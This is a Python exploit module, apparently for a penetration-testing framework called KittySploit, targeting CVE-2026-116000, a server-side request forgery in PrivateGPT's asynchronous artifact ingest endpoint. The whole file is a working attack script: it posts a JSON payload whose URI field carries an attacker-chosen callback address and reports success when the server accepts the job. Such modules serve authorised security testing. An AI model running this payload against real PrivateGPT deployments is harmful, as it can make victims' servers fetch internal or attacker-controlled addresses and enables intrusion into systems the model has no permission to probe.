#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-116000 — PrivateGPT UriArtifact ingest SSRF."""

from __future__ import annotations

import json
import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "PrivateGPT CVE-2026-116000 ingest SSRF",
        "description": (
            "Triggers /v1/artifacts/ingest/async with attacker-controlled uri. "
            "Confirm with OAST/callback separately; module checks task_id acceptance."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-116000"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-116000"],
        "tags": ["privategpt", "ssrf", "cve-2026-116000", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["network_probe"],
            "chain": {},
        },
    }

    callback_url = OptString(
        "http://127.0.0.1/",
        "URI value sent to ingest (use OAST/collaborator URL)",
        required=True,
    )

    def run(self):
        token = secrets.token_hex(4)
        payload = {
            "ingest_body": {
                "input": {"type": "uri", "value": str(self.callback_url)},
                "artifact": f"kitty-ssrf-{token}",
                "collection": "default",
            }
        }
        r = self.http_request(
            "POST",
            "/v1/artifacts/ingest/async",
            headers={"Content-Type": "application/json"},
            data=json.dumps(payload),
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("Ingest rejected")
            return False
        body = r.text or ""
        if "task_id" not in body:
            print_error("No task_id in response")
            return False
        print_success("PrivateGPT accepted UriArtifact ingest (SSRF primitive)")
        print_status(body[:500])
        self.set_info(
            severity="high",
            cve="CVE-2026-116000",
            callback=str(self.callback_url),
            marker=token,
        )
        return True